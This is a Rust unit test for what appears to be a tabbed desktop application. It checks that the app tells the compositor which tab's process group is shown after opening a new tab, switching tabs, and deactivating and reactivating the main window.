fn the_desktop_hears_which_tab_shows() {
    let mut desk = desk();
    desk.app.press("Ctrl+Shift+T");
    let shows = |desk: &mut Desk| {
        let lines = std::mem::take(&mut desk.app.told_desktop).into_iter();
        let shows = lines.filter_map(|line| match line {
            ToCompositor::Runs { pid, .. } => pid,
            _ => None,
        });
        shows.collect::<Vec<_>>().pop()
    };
    let groups = desk.groups.lock().unwrap().clone();
    assert_eq!(shows(&mut desk), Some(groups[1]));
    desk.app.press("Ctrl+Tab");
    assert_eq!(shows(&mut desk), Some(groups[0]));
    // Another desktop has replaced this one, and its window is there again.
    desk.app.leave_window("main");
    desk.app.activate_window("main");
    assert_eq!(shows(&mut desk), Some(groups[0]));
}
